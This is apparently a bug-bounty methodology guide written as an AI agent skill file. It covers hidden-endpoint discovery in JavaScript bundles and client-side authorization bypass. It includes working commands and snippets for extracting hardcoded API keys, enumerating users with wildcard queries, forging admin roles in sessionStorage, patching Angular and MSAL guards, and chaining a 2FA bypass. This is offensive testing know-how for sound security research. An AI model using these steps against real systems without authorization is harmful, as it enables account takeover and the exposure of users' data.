# Hidden Endpoint Discovery and Client-Side Authorization Bypass

## Overview

Four auth bypass techniques: hidden endpoints via JS bundle analysis, client-side-only auth guards, hardcoded API keys in bundles, admin/agent panels accessible by URL pattern alone. Each → ATO; often chainable.

---

## Technique 1: JS File Mining to Discover Hidden Endpoints

### Primary: jxscout static-analysis matches

During a hunt, jxscout ingests every JS/HTML file seen through the proxy and runs static analyzers, so hidden endpoints are usually **already extracted** — query its match DB instead of re-downloading bundles. Client mode is `jxscout-pro-v2 -c <command>`; it needs `JXSCOUT_PROJECT_NAME` set (present in the project `.env`). Full interface + all match kinds: `jxscout-static-analysis` skill (`${CLAUDE_PLUGIN_ROOT}/skills/jxscout-static-analysis/SKILL.md`).

```bash
# 1. See which match kinds this project extracted (config-dependent; may include fetch/xhr/graphql or custom kinds)
jxscout-pro-v2 -c list-match-kinds --json

# 2. Endpoint declarations — api_path is highest confidence
jxscout-pro-v2 -c get-matches --match-kind api_path --json

# 3. Generic paths, filtered to prefixes that skip the main nav
jxscout-pro-v2 -c get-matches --match-kind path --json --value-include "/api/"
jxscout-pro-v2 -c get-matches --match-kind path --json --value-include "/internal/"
jxscout-pro-v2 -c get-matches --match-kind path --json --value-include "/admin/"
jxscout-pro-v2 -c get-matches --match-kind path --json --value-include "/agent/"

# 4. Absolute URLs + hostnames — inter-domain auth flows, alternate API hosts
jxscout-pro-v2 -c get-matches --match-kind url --json
jxscout-pro-v2 -c get-matches --match-kind hostname --json

# 5. Narrow to one bundle, or to matches not yet reviewed
jxscout-pro-v2 -c get-matches --match-kind api_path --json --file-path-include "admin" --file-type js
jxscout-pro-v2 -c get-matches --match-kind api_path --json --show-only-unseen

# 6. Track triage — mark reviewed matches seen (by id, or bulk by kind + filter to dismiss noise)
jxscout-pro-v2 -c mark-matches-seen --match-ids 12,13,14
jxscout-pro-v2 -c mark-matches-seen --match-kind path --value-include "/static/"
```

Each `--json` match carries `match_value`, `file_path`, `position` (line/column), `file_type`, and `seen`. Pivot from `match_value` (the endpoint) to `file_path` + `position` to read the surrounding call and recover the HTTP method + body fields. Then cross-reference the declared endpoints against Caido HTTP History to isolate the ones the UI never actually calls — see `skills/gap-analysis/references/js-endpoint-extraction.md`.

### Methodology (supplementary / when jxscout is unavailable)

```bash
# Extract all URLs from JS bundles
grep -oP 'https?://[^\s"'"'"']+' *.js

# Recursive JS crawl
xnLinkFinder -i https://target.example.com -d -o links.txt

# Collect all JS URLs from page
getJS --url https://target.example.com

# Caido: HTTP History → filter .js → search for /api/, /v1/, /internal/, /admin/, /reports/
```

**Collection sources:**
- Browser DevTools > Sources panel
- Caido HTTP history filtered to `*.js`
- Wayback Machine (`https://web.archive.org/web/*/target.example.com/*.js`)
- `ffuf -u https://target.example.com/FUZZ.js -w wordlist.txt`

**Look for:**
- Routes not in main navigation (`/reports/thirdparty`, `/internal/admin`, `/agent/`)
- Inter-domain auth flows
- Auth responses trusting `userid`/`orgid` identifiers vs opaque tokens
- Endpoints creating alternative access types (third-party users, guest users)

### Exploiting Weak Auth on Hidden Endpoints

If hidden login returns only user identifiers (not opaque session token):
```
HTTP/1.1 200 OK
{"orgid": "ORG-123", "userid": "USER-456", ...}
```

Test: log in to hidden portal → note auth response fields → replay with another user's identifiers (obtained via IDOR or enumeration) → if app grants access, session binding absent.

### 2FA Bypass Chained with Hidden Endpoint

If 2FA verification endpoint accepts requests without session cookie from prior step:
1. Discover hidden login portal via JS analysis.
2. Log in with valid credentials; capture `orgid` + `userid`.
3. Enumerate victim's `orgid`/`userid` (sequential IDs, IDOR).
4. Replay login with victim's identifiers.
5. If 2FA required: trigger 2FA for victim, submit OTP without prior session → 2FA bypassed.

---

## Technique 2: Angular Bundle — Hardcoded API Key + Wildcard User Enumeration + Client-Side AuthZ Bypass

### Anti-patterns

- API key embedded in compiled JavaScript
- Authorization enforced only by Angular `canActivate` guards (client-side)
- User search API allows wildcard values returning all users
- Backend trusts `role` value from sessionStorage without server-side verification

### Step 1: Extract Hardcoded API Key

```bash
curl https://app.target.example.com/main.abc123.js -o main.js

grep -oE '"[xX]-[aA]pi-[kK]ey":\s*"[^"]+"' main.js
grep -oE 'apiKey:\s*"[^"]+"' main.js
grep -oE 'Authorization.*Bearer\s+[A-Za-z0-9+/=]{20,}' main.js
grep -oE 'apiKey["\s:]+[a-zA-Z0-9+/]{20,}' main.js
```

Or in DevTools: Sources panel → search (`Ctrl+F`) for `x-api-key`, `apiKey`, `Authorization: Bearer`, `api_key`.

Or query jxscout's `secret` matches — it flags hardcoded keys/tokens across every ingested bundle, so the key is often already surfaced:

```bash
jxscout-pro-v2 -c get-matches --match-kind secret --json
jxscout-pro-v2 -c get-matches --match-kind secret --json --value-include "api"
```

### Step 2: Enumerate Users via Wildcard

```bash
curl "https://api.target.example.com/users?email=me@example.com" \
  -H "x-api-key: EXTRACTED_KEY"

curl "https://api.target.example.com/users?email=all" \
  -H "x-api-key: EXTRACTED_KEY"

for value in "all" "*" "%" "" "@company.com" "undefined" "null"; do
    curl -s "https://api.target.example.com/users?email=$value" \
         -H "x-api-key: EXTRACTED_KEY" | jq '.count // length'
done
```

### Step 3: Bypass Angular Auth Guards

**Approach A: Modify sessionStorage**
```javascript
sessionStorage.setItem('user', JSON.stringify({
    email: 'admin@company.com',
    role: 'GlobalAdmin',
    region: 'ALL'
}));
// Navigate to admin route — guard reads role from sessionStorage
```

**Approach B: Override canActivate via Angular Injector**
```javascript
const injector = ng.getInjector(document.querySelector('app-root'));
const router = injector.get(ng.core.Router);
// Locate and patch auth guard to always return true
```

**Approach C: Patch MSAL Guard**
```javascript
Object.defineProperty(window, 'msalUser', {
    get: function() {
        return {localAccountId: 'fake-id', username: 'admin@company.com'};
    }
});
```

---

## Technique 3: Hidden Registration Endpoints on Nested Subdomains

```bash
# Multi-level subdomain enumeration
bbot -t target.example.com -p subdomain-enum --output-modules subdomains
bbot -t services.target.example.com -p subdomain-enum

# Google dorks
site:*.services.target.example.com
```

Probe common registration paths on discovered subdomains:
```
/register /signup /sign-up /get-started /new-user /create-account /join /invite /enroll
```

Target types: Gitea, Gogs, GitLab CE, Jira, Confluence, CI/CD panels — may have disabled UI but functional registration route.

---

## Technique 4: Unauthenticated Agent/Admin Panel via URL Pattern

URL itself acts as both identifier and authenticator — no session check after account creation. Redirect URL after signup reveals panel path structure.

```
target.example.com/agent/<brokerage_name>/<username>
target.example.com/admin/<org_id>/<user_id>
target.example.com/partner/<partner_slug>
```

**Detection:**
1. Create any account type (agent, broker, partner).
2. Inspect redirect URL — look for predictable path components.
3. Open redirect URL in fresh incognito (no cookies) — if access granted, auth is absent.

```bash
ffuf -u https://target.example.com/agent/FUZZ/admin \
     -w company-names.txt \
     -mc 200
```

**CWE-306:** Missing Authentication for Critical Function. Distinct from IDOR — no authorization check at all.

---

## JS Mining Pipeline

> When jxscout is running (default during a hunt), prefer its match DB — see **Technique 1 → Primary: jxscout static-analysis matches**. The manual pipeline below is the fallback for one-off bundles or when jxscout is unavailable.

```bash
# 1. Collect JS URLs
getJS --url https://target.example.com --output js_urls.txt

# 2. Download bundles
wget -i js_urls.txt -P ./js_bundles/

# 3. Extract paths and URLs
grep -ohP '(?<=["\x27])/[a-zA-Z0-9/_\-\.]+(?=["\x27])' js_bundles/*.js | sort -u > paths.txt
grep -ohP 'https?://[^\s"'"'"']+' js_bundles/*.js | sort -u >> paths.txt

# 4. Probe extracted paths
ffuf -u https://target.example.com/FUZZ -w paths.txt -mc 200,301,302,403

# 5. Auth strings in bundle
grep -iE 'canActivate|authGuard|isAuthenticated|apiKey|hardcoded|x-api-key' js_bundles/*.js
```

### Session Binding Verification

| Response content | Security assessment |
|---|---|
| Opaque session token (UUID, JWT with signature) | Secure — verify token validated server-side |
| `userid` / `orgid` integer or UUID | Likely vulnerable — test replay with other IDs |
| No token at all (redirect only) | Check if redirect URL is access mechanism |
| Role/permission fields in response | Check if server re-validates or trusts client claim |

---

## Notes

- Hidden endpoints via JS mining frequently skip hardening applied to public endpoints — rate limiting, CSRF, auth strength all worth retesting.
- `canActivate` bypass and sessionStorage manipulation work only when backend doesn't independently verify role/session.
- Nested subdomains running separate stacks may be on different vulnerability timelines — confirm scope before reporting.
